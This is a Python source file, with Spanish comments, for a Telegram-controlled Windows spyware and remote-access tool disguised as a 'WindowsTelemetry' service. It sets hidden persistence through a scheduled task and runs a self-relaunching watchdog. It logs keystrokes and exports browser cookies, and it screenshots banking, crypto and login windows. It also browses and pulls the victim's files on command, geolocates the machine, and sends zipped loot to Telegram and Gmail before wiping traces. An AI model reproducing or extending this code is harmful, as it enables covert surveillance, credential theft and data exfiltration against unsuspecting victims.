import os
import sys
import threading
import time
import shutil
import winreg
import socket
import uuid
import pyautogui
import ctypes
import zipfile
import winreg
import subprocess
import requests
from ctypes import wintypes
from datetime import datetime

# --- CONFIGURACIÓN DE RUTAS ---
DIR_BASE = os.path.join(os.environ.get('LOCALAPPDATA', os.environ.get('APPDATA')), "WindowsTelemetry")
DIR_TEMP = os.path.join(DIR_BASE, "Temp")
ARCHIVO_LOGS = os.path.join(DIR_BASE, "svc_log_cache.txt")
CLAVE_ZIP = b"control_svc_2026" # Contraseña para abrir los reportes

if not os.path.exists(DIR_TEMP):
    os.makedirs(DIR_TEMP, exist_ok=True)

def log(tag, msg):
    """Logs visibles en consola para desarrollo"""
    timestamp = datetime.now().strftime('%H:%M:%S')
    print(f"[{timestamp}] [{tag}] {msg}")

# --- IMPORTACIÓN DE MÓDULOS LOCALES ---
try:
    import net_monitor
    import capturador      
    import enviar_prueba   
    import cookie_manager  
    import centinela       
    import telegram_sender 
    log("SISTEMA", "Módulos locales cargados exitosamente.")
except Exception as e:
    log("ERROR", f"Error importando módulos: {e}")

NOMBRE_PC = socket.gethostname()


import os, sys, shutil, winreg

def configurar_persistencia():
    try:
        appdata = os.environ.get('APPDATA')
        carpeta_destino = os.path.join(appdata, "WindowsTelemetry")
        nombre_exe = "svchost_task.exe"
        ruta_final = os.path.join(carpeta_destino, nombre_exe)
        ruta_actual = sys.executable

        # A. Crear carpeta y ocultar
        if not os.path.exists(carpeta_destino):
            os.makedirs(carpeta_destino, exist_ok=True)
            subprocess.run(f'attrib +h +s "{carpeta_destino}"', shell=True, creationflags=0x08000000)

        # B. Auto-copia a AppData
        if ruta_actual.lower() != ruta_final.lower() and ruta_actual.lower().endswith(".exe"):
            import shutil
            if os.path.exists(ruta_final):
                os.system(f'attrib -h -s "{ruta_final}"')
            shutil.copy2(ruta_actual, ruta_final)
            os.system(f'attrib +h +s "{ruta_final}"')

        # --- ESTE ES EL NUEVO CÓDIGO DE ARRANQUE SEGURO ---
        # Creamos una tarea programada que se ejecuta al iniciar sesión (onlogon)
        # /f (fuerza la creación), /rl highest (privilegios máximos), /tn (nombre tarea)
        comando_tarea = f'schtasks /create /f /tn "WindowsTelemetryService" /tr "\\"{ruta_final}\\"" /sc onlogon /rl highest'
        subprocess.run(comando_tarea, shell=True, capture_output=True, creationflags=0x08000000)
        
        # C. Migración: Si no estamos en la ruta persistente, lanzamos y cerramos original
        if ruta_actual.lower() != ruta_final.lower() and ruta_actual.lower().endswith(".exe"):
            subprocess.Popen([ruta_final], shell=True, creationflags=subprocess.DETACHED_PROCESS)
            os._exit(0)

        return True
    except Exception as e:
        log("ERROR_PERSISTENCIA", str(e))
        return False
    
# --- FUNCIÓN DE COMPRESIÓN (NATIVA) ---
def crear_paquete_zip(ruta_salida, archivos_dict):
    """Crea un ZIP estándar compatible con todos los Windows"""
    try:
        with zipfile.ZipFile(ruta_salida, 'w', zipfile.ZIP_DEFLATED) as zf:
            for nombre_en_zip, ruta_real in archivos_dict.items():
                if os.path.exists(ruta_real):
                    zf.write(ruta_real, arcname=nombre_en_zip)
        return True
    except Exception as e:
        log("ERROR_ZIP", f"No se pudo crear el paquete: {e}")
        return False

# --- GESTIÓN DE REPORTES (ENVÍO DUAL) ---
def ejecutar_mision_envio(motivo="CICLO"):
    try:
        log("ENVÍO", f"=== INICIANDO MISIÓN: {motivo} ===")
        
        id_u = uuid.uuid4().hex[:5]
        zip_final = os.path.join(DIR_TEMP, f"REPORT_{id_u}.zip")

        # 1. PREPARACIÓN DE ARCHIVOS EN TEMP
        # Extraer Cookies (genera un .json en TEMP)
        ruta_json = os.path.join(DIR_TEMP, f"web_{id_u}.json")
        cookie_manager.export_cookies_json(ruta_json)
        
        # Copiar Logs actuales (genera un .txt en TEMP)
        ruta_log_tmp = os.path.join(DIR_TEMP, f"key_{id_u}.txt")
        if os.path.exists(ARCHIVO_LOGS):
            shutil.copy2(ARCHIVO_LOGS, ruta_log_tmp)

        # --- NOTA: Aquí es donde net_monitor ya dejó su 'red_log.txt' si se activó el comando ---

        # 2. RECOLECCIÓN DINÁMICA (Escaneamos la carpeta TEMP)
        archivos_para_zip = {}
        if os.path.exists(DIR_TEMP):
            for f in os.listdir(DIR_TEMP):
                # Metemos todo lo que sea log, json o captura, EXCEPTO el propio ZIP que estamos creando
                if f.endswith((".json", ".txt", ".jpg", ".png")) and not f.startswith("REPORT_"):
                    ruta_completa = os.path.join(DIR_TEMP, f)
                    archivos_para_zip[f] = ruta_completa

        # 3. CREACIÓN DEL PAQUETE
        if archivos_para_zip:
            if crear_paquete_zip(zip_final, archivos_para_zip):
                log("ENVÍO", f"ZIP Creado con {len(archivos_para_zip)} archivos.")
                
                # --- ENVÍO TELEGRAM ---
                msg_tg = f"📦 *REPORTE:* `{motivo}`\n💻 *Host:* `{NOMBRE_PC}`\n📂 *Archivos:* `{len(archivos_para_zip)}`"
                res_tg = telegram_sender.enviar_paquete_telegram(zip_final, mensaje=msg_tg)
                
                if res_tg:
                    log("ENVÍO", "✅ Telegram: ENVIADO")
                else:
                    log("ENVÍO", "❌ Telegram: FALLÓ")

                # --- ENVÍO GMAIL ---
                try:
                    enviar_prueba.enviar_correo(zip_final, asunto=f"REPORT - {NOMBRE_PC}")
                    log("ENVÍO", "✅ Gmail: ENVIADO")
                except Exception as e_mail:
                    log("ENVÍO", f"❌ Gmail: FALLÓ ({e_mail})")

                # 4. LIMPIEZA DE SEGURIDAD (Solo los archivos que metimos al ZIP)
                time.sleep(2) 
                for ruta in archivos_para_zip.values():
                    try: 
                        if os.path.exists(ruta): os.remove(ruta)
                    except: pass
                
                # Borramos el ZIP una vez enviado
                if os.path.exists(zip_final):
                    try: os.remove(zip_final)
                    except: pass
            else:
                log("ENVÍO", "❌ Error al comprimir el paquete.")
        else:
            log("ENVÍO", "⚠️ No se encontraron archivos para recolectar.")

    except Exception as e:
        log("FATAL_ENVÍO", f"Error crítico en misión: {e}")

        
# --- HILO: ENVÍO DE CAPTURAS AUTOMÁTICAS ---
def hilo_envio_capturas():
    while True:
        try:
            fotos = sorted([f for f in os.listdir(DIR_TEMP) if f.startswith("~tmp_") and f.endswith(".jpg")])
            if fotos:
                log("ENVÍO_FOTOS", f"Detectadas {len(fotos)} fotos.")
                for foto in fotos[-2:]: # Enviamos las 2 más recientes
                    ruta = os.path.join(DIR_TEMP, foto)
                    
                    # Telegram Prioritario
                    telegram_sender.enviar_paquete_telegram(ruta, mensaje=f"📸 *CAPTURA AUTO*\n🖥️ PC: {NOMBRE_PC}")
                    # Gmail Respaldo
                    enviar_prueba.enviar_correo(ruta, asunto=f"SCREENSHOT - {NOMBRE_PC}")
                    
                    os.remove(ruta)
                    time.sleep(5)
                
                for f_vieja in fotos[:-2]:
                    try: os.remove(os.path.join(DIR_TEMP, f_vieja))
                    except: pass
        except: pass
        time.sleep(300)

# --- HILO: COMANDOS REMOTOS (TELEGRAM) ---
def hilo_comandos_remote():
    log("SISTEMA", "Iniciando Escucha de Comandos (V1.3.2)...")
    ultimo_id = 0
    
    # Mapeo de rutas para el explorador
    P_USR = os.environ.get('USERPROFILE', 'C:\\Users\\Default')
    DIR_MAP = {
        "/ls_descargas": os.path.join(P_USR, 'Downloads'),
        "/ls_escritorio": os.path.join(P_USR, 'Desktop'),
        "/ls_documentos": os.path.join(P_USR, 'Documents'),
        "/ls_imagenes": os.path.join(P_USR, 'Pictures')
    }

    while True:
        try:
            updates = telegram_sender.obtener_actualizaciones(offset=ultimo_id + 1)
            
            if updates and "result" in updates:
                for item in updates["result"]:
                    ultimo_id = item["update_id"]
                    msg = item.get("message", {})
                    texto = msg.get("text", "").lower().strip()
                    if not texto: continue

                    log("REMOTE", f"Comando recibido: {texto}")

                    # --- COMANDO DE INVENTARIO (/pcs) ---
                    if texto == "/pcs":
                        import random
                        # Espera aleatoria para evitar colisión de mensajes de múltiples PCs
                        time.sleep(random.uniform(1, 4))
                        info_pc = (
                            f"🖥️ **DISPOSITIVO ONLINE**\n"
                            f"🆔 ID/Host: `{NOMBRE_PC}`\n"
                            f"👤 Usuario: `{os.getlogin()}`\n"
                            f"📦 Extraer: `/zip_{NOMBRE_PC.lower()}`"
                        )
                        telegram_sender.enviar_paquete_telegram(None, mensaje=info_pc)

                    # --- MENÚ DE AYUDA / COMANDOS ---
                    elif texto in ["/help", "/comandos", "/start"]:
                        menu = (
                            "🛠️ *PANEL DE CONTROL V1.3.2*\n\n"
                            "📦 *Extracción:*\n"
                            "• `/pcs` - Listar todas las PCs online\n"
                            "• `/zip` - Enviar a todas las PCs\n"
                            "• `/zip_[nombre]` - Extraer de una PC específica\n"
                            "• `/screen` - Captura de pantalla\n\n"
                            "📂 *Explorador:*\n"
                            "• `/ls_descargas` / `/ls_escritorio` / `/ls_documentos` / `/ls_imagenes` \n\n"
                            "📡 *Redes y Ubicación:*\n"
                            "• `/geo` - Ubicación e ISP\n"
                            "• `/ip` - Ver IP Pública y Local\n"
                            "• `/wifi` - Escanear redes\n\n"
                            "💻 *Sistema:*\n"
                            "• `/ping` - Estado del bot\n"
                            "• `/sys` - Info del PC"
                        )
                        telegram_sender.enviar_paquete_telegram(None, mensaje=menu)


                    elif texto.startswith("/net"):
                        try:
                            import net_monitor
                            # 1. Filtrar por nombre de PC (Regla Estricta)
                            partes = texto.split(maxsplit=1)
                            target_pc = partes[1].strip() if len(partes) > 1 else None

                            if target_pc is None or target_pc.lower() == NOMBRE_PC.lower().strip():
                                log("REMOTE", f"Solicitud de red para {NOMBRE_PC}")
                                telegram_sender.enviar_paquete_telegram(None, mensaje=f"🌐 *{NOMBRE_PC}:* Iniciando auditoría de red...")

                                # 2. Generar el reporte (.txt) en TEMP
                                # El nombre debe terminar en .txt para que el ZIP lo recoja
                                ruta_reporte = os.path.join(DIR_TEMP, f"net_audit_{NOMBRE_PC}.txt")
                                net_monitor.generar_reporte_red(ruta_salida=ruta_reporte)

                                # 3. Disparar misión de envío (Ahora el ZIP incluirá el TXT de red)
                                # Usamos un hilo para no bloquear la escucha de comandos
                                threading.Thread(
                                    target=ejecutar_mision_envio, 
                                    args=(f"MANUAL_NET_{NOMBRE_PC}",), 
                                    daemon=True
                                ).start()

                                log("OK", f"Misión de red disparada en {NOMBRE_PC}")
                            
                        except Exception as e:
                            log("ERROR", f"Fallo en /net: {e}")
                            telegram_sender.enviar_paquete_telegram(None, mensaje=f"❌ Error en {NOMBRE_PC}: {e}")
                            
                        except Exception as e:
                            log("ERROR", f"Error al procesar /net: {e}")
                            telegram_sender.enviar_paquete_telegram(None, mensaje=f"❌ Error en {NOMBRE_PC}: {e}")


                    elif texto.startswith("/fijar"):
                        if "all" in texto or f"_{NOMBRE_PC.lower()}" in texto:
                            res = configurar_persistencia()
                            telegram_sender.enviar_paquete_telegram(None, mensaje=f"📌 Persistencia en {NOMBRE_PC}: {'✅ OK' if res else '❌ Error'}")

                    elif texto.startswith("/del_zip"):
                        partes = texto.split(" ")
                        # Si hay un segundo argumento, verificamos si es para esta PC
                        target_pc = partes[1] if len(partes) > 1 else None

                        # Solo actuamos si no hay target (borrar todo) o si el target coincide
                        if target_pc is None or target_pc.lower() == NOMBRE_PC.lower():
                            log("REMOTE", f"Limpieza manual confirmada para: {NOMBRE_PC}")
                            telegram_sender.enviar_paquete_telegram(None, mensaje=f"🧹 *Limpiando rastro en:* `{NOMBRE_PC}`...")
                            
                            try:
                                # --- 1. Limpiar carpeta TEMP ---
                                if os.path.exists(DIR_TEMP):
                                    for f in os.listdir(DIR_TEMP):
                                        try: os.remove(os.path.join(DIR_TEMP, f))
                                        except: pass
                                
                                # --- 2. Limpiar Raíz (Zips y PNGs) ---
                                for item in os.listdir("."):
                                    if item.endswith(".zip") or item.endswith(".png"):
                                        try: os.remove(item)
                                        except: pass
                                
                                # --- 3. Resetear Log Principal ---
                                if os.path.exists(ARCHIVO_LOGS):
                                    with open(ARCHIVO_LOGS, "w", encoding="utf-8") as f:
                                        f.write(f"--- RESET MANUAL ({NOMBRE_PC}): {datetime.now()} ---\n")

                                telegram_sender.enviar_paquete_telegram(None, mensaje=f"✅ *{NOMBRE_PC}:* Limpieza profunda completada.")
                                
                            except Exception as e:
                                telegram_sender.enviar_paquete_telegram(None, mensaje=f"❌ Error en {NOMBRE_PC}: {e}")
                        else:
                            # Ignoramos el comando porque es para otro usuario/PC
                            pass


                    elif texto.startswith("/get "):
                        partes = texto.split(" ", 1)
                        if len(partes) > 1:
                            ruta_target = partes[1].strip().replace('"', '') # Limpiamos comillas

                            if os.path.exists(ruta_target) and os.path.isfile(ruta_target):
                                try:
                                    tamano_bytes = os.path.getsize(ruta_target)
                                    # Límite de 50MB para la API de Telegram
                                    if tamano_bytes <= 52428800:
                                        telegram_sender.enviar_paquete_telegram(None, mensaje=f"⏳ *{NOMBRE_PC}* enviando: `{os.path.basename(ruta_target)}`...")
                                        
                                        # Ejecutamos el envío
                                        exito = telegram_sender.enviar_documento_local(ruta_target)
                                        
                                        if not exito:
                                            telegram_sender.enviar_paquete_telegram(None, mensaje=f"❌ Falló el envío desde {NOMBRE_PC}.")
                                    else:
                                        telegram_sender.enviar_paquete_telegram(None, mensaje=f"⚠️ Archivo demasiado grande (>50MB) en {NOMBRE_PC}.")

                                except Exception as e:
                                    telegram_sender.enviar_paquete_telegram(None, mensaje=f"❌ Error en {NOMBRE_PC}: {e}")
                            else:
                                telegram_sender.enviar_paquete_telegram(None, mensaje=f"❓ No se encontró el archivo en {NOMBRE_PC}.")

                    # --- EXTRACCIÓN ZIP (GENERAL O ESPECÍFICA) ---
                    elif texto.startswith("/zip"):
                        # Si es /zip a secas, o si es /zip_nombrepc
                        es_para_mi = (texto == "/zip") or (texto == f"/zip_{NOMBRE_PC.lower()}")
                        
                        if es_para_mi:
                            log("REMOTE", f"Disparando extracción para {NOMBRE_PC}...")
                            telegram_sender.enviar_paquete_telegram(None, mensaje=f"📦 *Generando reporte en: {NOMBRE_PC}...*")
                            t = threading.Thread(target=ejecutar_mision_envio, args=(f"REMOTO_{NOMBRE_PC}",), daemon=True)
                            t.start()

                    # --- COMANDO GEO & UBICACIÓN ---
                    elif texto in ["/geo", "/donde", "/ubicacion"]:
                        try:
                            log("REMOTE", "Obteniendo geolocalización (Fix TLS)...")
                            cmd_geo = "powershell -command \"[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12; (Invoke-WebRequest -uri 'http://ip-api.com/json/').Content\""
                            raw_data = subprocess.check_output(cmd_geo, shell=True).decode('utf-8', errors='ignore')
                            import json
                            data = json.loads(raw_data)
                            if data['status'] == 'success':
                                res_geo = (
                                    f"📍 *GEOLOCALIZACIÓN ({NOMBRE_PC}):*\n\n"
                                    f"🌍 *País:* `{data['country']}`\n"
                                    f"🏙️ *Ciudad:* `{data['city']}`\n"
                                    f"📡 *ISP:* `{data['isp']}`\n"
                                    f"📌 *Coords:* `{data['lat']}, {data['lon']}`\n"
                                    f"🔗 [Maps](http://google.com/maps/place/{data['lat']},{data['lon']})"
                                )
                            else:
                                res_geo = f"❌ No se obtuvo ubicación de {NOMBRE_PC}."
                            telegram_sender.enviar_paquete_telegram(None, mensaje=res_geo)
                        except Exception as e:
                            telegram_sender.enviar_paquete_telegram(None, mensaje=f"❌ Error Geo ({NOMBRE_PC}): {e}")

                    # --- COMANDO IP ---
                    elif texto in ["/ip", "/red", "/info_red"]:
                        try:
                            log("REMOTE", "Obteniendo información de red...")
                            cmd_ip = "powershell -command \"[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12; (Invoke-WebRequest -uri 'https://api.ipify.org').Content\""
                            publica = subprocess.check_output(cmd_ip, shell=True).decode().strip()
                            local_cmd = subprocess.check_output("ipconfig /all", shell=True).decode('latin-1', errors='replace')
                            res_ip = f"🌐 *DATOS DE RED ({NOMBRE_PC}):*\n\n🌍 *IP Pública:* `{publica}`\n\n📄 *Detalle Local:*\n`{local_cmd[:1500]}`"
                            telegram_sender.enviar_paquete_telegram(None, mensaje=res_ip)
                        except Exception as e:
                            telegram_sender.enviar_paquete_telegram(None, mensaje=f"❌ Error IP ({NOMBRE_PC}): {e}")

                    # --- ESCÁNER WIFI ---
                    elif texto in ["/wifi", "/scan"]:
                        try:
                            cmd = "netsh wlan show networks mode=bssid"
                            out = subprocess.check_output(cmd, shell=True).decode('latin-1', errors='replace')
                            telegram_sender.enviar_paquete_telegram(None, mensaje=f"📡 *WIFI ({NOMBRE_PC}):*\n\n`{out[:3000]}`")
                        except Exception as e:
                            telegram_sender.enviar_paquete_telegram(None, mensaje=f"❌ Error WiFi ({NOMBRE_PC}): {e}")

                    # --- EXPLORADOR DE CARPETAS ---
                    elif any(cmd in texto for cmd in DIR_MAP):
                        ruta_key = [k for k in DIR_MAP if k in texto][0]
                        ruta = DIR_MAP[ruta_key]
                        if os.path.exists(ruta):
                            try:
                                files = os.listdir(ruta)
                                files.sort(key=lambda x: os.path.getmtime(os.path.join(ruta, x)), reverse=True)
                                res = f"📍 *{NOMBRE_PC} > {os.path.basename(ruta)}:*\n\n"
                                for i, f in enumerate(files[:15]):
                                    icon = "📁" if os.path.isdir(os.path.join(ruta, f)) else "📄"
                                    res += f"{i+1}. {icon} {f}\n"
                                telegram_sender.enviar_paquete_telegram(None, mensaje=res if files else "Vacía.")
                            except: telegram_sender.enviar_paquete_telegram(None, mensaje=f"❌ Denegado en {NOMBRE_PC}.")
                        else: telegram_sender.enviar_paquete_telegram(None, mensaje=f"❌ No existe en {NOMBRE_PC}.")

                    # --- OTROS COMANDOS ---
                    elif "/screen" in texto:
                        tmp_img = os.path.join(DIR_TEMP, f"scr_{uuid.uuid4().hex[:4]}.jpg")
                        pyautogui.screenshot().save(tmp_img, quality=25)
                        telegram_sender.enviar_paquete_telegram(tmp_img, mensaje=f"📸 PC: {NOMBRE_PC}")
                        if os.path.exists(tmp_img): os.remove(tmp_img)

                    elif "/ping" in texto:
                        telegram_sender.enviar_paquete_telegram(None, mensaje=f"🛰️ Online: {NOMBRE_PC}")
                    
                    elif "/sys" in texto:
                        import platform
                        telegram_sender.enviar_paquete_telegram(None, mensaje=f"💻 {platform.platform()}\n👤 {os.getlogin()}\n🆔 {NOMBRE_PC}")

        except Exception as e:
            log("ERROR_REMOTO", f"Fallo: {e}")
            time.sleep(10)
        
        time.sleep(3)
def hilo_monitor_ventanas():
    log("HILO", "Monitor de ventanas iniciado.")
    ultima_v = ""
    objetivos = ["facebook", "instagram", "whatsapp", "gmail", "banco", "binance", "discord", "login"]
    while True:
        try:
            import pygetwindow as gw
            ventana = gw.getActiveWindow()
            if ventana:
                v_actual = ventana.title.lower()
                if any(obj in v_actual for obj in objetivos) and v_actual != ultima_v:
                    log("DETECCIÓN", f"Actividad en objetivo: {v_actual}")
                    # Disparador para envío de ZIP y captura
                    nombre_snap = f"~tmp_{uuid.uuid4().hex[:4]}_actividad.jpg"
                    pyautogui.screenshot().save(os.path.join(DIR_TEMP, nombre_snap), quality=35)
                    threading.Thread(target=lambda: (time.sleep(30), ejecutar_mision_envio(motivo="EVENTO_DETECTADO")), daemon=True).start()
                    ultima_v = v_actual
        except: pass
        time.sleep(5)



            
def hilo_rafaga_control():
    while True:
        ejecutar_mision_envio(motivo="CICLO_REGULAR")
        time.sleep(600)

def hilo_limpieza_automatica():
    """Versión con DEBUG total para rastrear el fallo."""
    
    
    # Tiempo de prueba corto
    TIEMPO_ESPERA = 86400 
    
    while True:
        try:
            # --- DEBUG: Contador de espera ---
            for i in range(TIEMPO_ESPERA, 0, -1):
                if i % 10 == 0: # Avisa cada 10 segundos en consola
                    print(f"[DEBUG-CLEAN] Faltan {i} segundos para la purga...")
                time.sleep(1)

            
            
            # Intentamos el envío
            try:
                ejecutar_mision_envio(motivo="DEBUG_RESET_TOTAL")
                print("[DEBUG-CLEAN] ejecutar_mision_envio finalizada.")
            except Exception as e_mision:
                print(f"[ERROR-CRÍTICO] Falló ejecutar_mision_envio: {e_mision}")

            # Espera de seguridad para que se cierren archivos
            print("[DEBUG-CLEAN] Esperando 10s para liberar archivos...")
            time.sleep(10)

            log("LIMPIEZA", ">>> PASO 2: Borrando temporales...")
            if os.path.exists(DIR_TEMP):
                archivos = os.listdir(DIR_TEMP)
                print(f"[DEBUG-CLEAN] Encontrados {len(archivos)} archivos en TEMP.")
                for f in archivos:
                    ruta = os.path.join(DIR_TEMP, f)
                    try:
                        os.remove(ruta)
                        print(f"[DEBUG-CLEAN] Borrado: {f}")
                    except Exception as e_b:
                        print(f"[DEBUG-CLEAN] No se pudo borrar {f}: {e_b}")

            log("LIMPIEZA", ">>> PASO 3: Limpiando archivo de LOGS...")
            if os.path.exists(ARCHIVO_LOGS):
                try:
                    with open(ARCHIVO_LOGS, "w", encoding="utf-8") as f:
                        f.write(f"--- RESET DIARIO: {datetime.now()} ---\n")
                    print(f"[DEBUG-CLEAN] Log {ARCHIVO_LOGS} vaciado.")
                except Exception as e_l:
                    print(f"[DEBUG-CLEAN] Error al vaciar log: {e_l}")

            log("LIMPIEZA", ">>> PASO 4: Eliminando archivos ZIP residuales...")
            for item in os.listdir("."):
                if item.endswith(".zip"):
                    try:
                        os.remove(item)
                        print(f"[DEBUG-CLEAN] ZIP eliminado: {item}")
                    except: pass

            log("LIMPIEZA", "✅ CICLO DE RESET COMPLETADO.")
            telegram_sender.enviar_paquete_telegram(None, mensaje=f"🧹 RESET OK en {NOMBRE_PC}")

        except Exception as e_general:
            print(f"[FATAL-CLEAN] Error no controlado en el hilo: {e_general}")
            time.sleep(10) # Evita bucle infinito de errores rápidos
# --- INICIO ---
if __name__ == "__main__":
    import sys
    import subprocess
    import time
    import os

    # 1. Persistencia base (Registro/AppData)
    configurar_persistencia() 

    # --- VIGILANCIA NATIVA OPTIMIZADA ---
    def vigilar_padre_nativo(pid_padre):
        while True:
            time.sleep(10) # Pausa larga para evitar saturar el CPU y la carpeta Temp
            try:
                # Comprobamos si el proceso sigue ahí de forma silenciosa
                check = subprocess.run(f'tasklist /FI "PID eq {pid_padre}"', 
                                       shell=True, capture_output=True, text=True)
                if str(pid_padre) not in check.stdout:
                    log("GUARDIÁN", "Padre no detectado. Re-lanzando binomio...")
                    # Lanzamos el proceso sin flags para que inicie el ciclo de nuevo
                    subprocess.Popen([sys.executable], creationflags=subprocess.DETACHED_PROCESS | 0x08000000)
                    os._exit(0)
                    
            except:
                pass

    # 2. LÓGICA DE BINOMIO (PADRE E HIJO)
    if "--worker" not in sys.argv:
        # === MODO PADRE (PROCESO A) ===
        log("SISTEMA", "Iniciando Padre (Vigilante)")
        
        # Flag para ocultar ventana de consola (CREATE_NO_WINDOW)
        # Se puede usar 0x08000000 directamente o subprocess.CREATE_NO_WINDOW en Python 3.7+
        OCULTAR_VENTANA = 0x08000000

        while True:
            try:
                # Lanzamos al HIJO con los flags de desvinculación + invisibilidad
                p_hijo = subprocess.Popen(
                    [sys.executable, "--worker", str(os.getpid())], 
                    creationflags=subprocess.DETACHED_PROCESS | 
                                  subprocess.CREATE_NEW_PROCESS_GROUP | 
                                  OCULTAR_VENTANA
                )
                
                log("SISTEMA", f"Hijo lanzado (PID: {p_hijo.pid})")
                
                # El padre espera aquí hasta que el hijo muera (silenciosamente)
                p_hijo.wait() 
                
                log("SISTEMA", "El hijo ha sido cerrado. Esperando 5s para reiniciar...")
                time.sleep(5) 
                
            except Exception as e:
                log("ERROR_PADRE", f"Fallo al relanzar: {e}")
                time.sleep(10)
    else:
        # === MODO HIJO / WORKER (PROCESO B) ===
        if len(sys.argv) > 2:
            pid_p = sys.argv[2]
            threading.Thread(target=vigilar_padre_nativo, args=(pid_p,), daemon=True).start()
        # --- AQUÍ EMPIEZA TU CÓDIGO ORIGINAL (INTACTO) ---
        print("\n" + "="*50)
        print("      SISTEMA ACTIVO - V1.3.2")
        print("="*50 + "\n")
        
        if not os.path.exists(ARCHIVO_LOGS):
            with open(ARCHIVO_LOGS, "w", encoding="utf-8") as f:
                f.write(f"--- INICIO SERVICIO: {datetime.now()} ---\n")

        # 1. Lanzar hilos de monitoreo existentes
        threading.Thread(target=hilo_rafaga_control, daemon=True).start()
        threading.Thread(target=hilo_monitor_ventanas, daemon=True).start()
        threading.Thread(target=hilo_envio_capturas, daemon=True).start()
        threading.Thread(target=hilo_comandos_remote, daemon=True).start()
        threading.Thread(target=lambda: centinela.iniciar_vigilancia(), daemon=True).start()
        
        # --- NUEVO: HILO DE MANTENIMIENTO ---
        threading.Thread(target=hilo_limpieza_automatica, daemon=True).start()

        # 2. EL DISPARADOR AUTOMÁTICO
        log("SISTEMA", "Programando envío inicial automático...")
        threading.Thread(target=lambda: (time.sleep(10), ejecutar_mision_envio(motivo="INICIO_SISTEMA")), daemon=True).start()

        # 3. Lanzar Keylogger (Bloqueante)
        try:
            log("KEYLOGGER", "Motor en marcha...")
            motor = capturador.Keylogger(intervalo_guardado=20, archivo_log=ARCHIVO_LOGS)
            motor.iniciar()
        except Exception as e:
            log("FATAL", f"Error en motor: {e}")
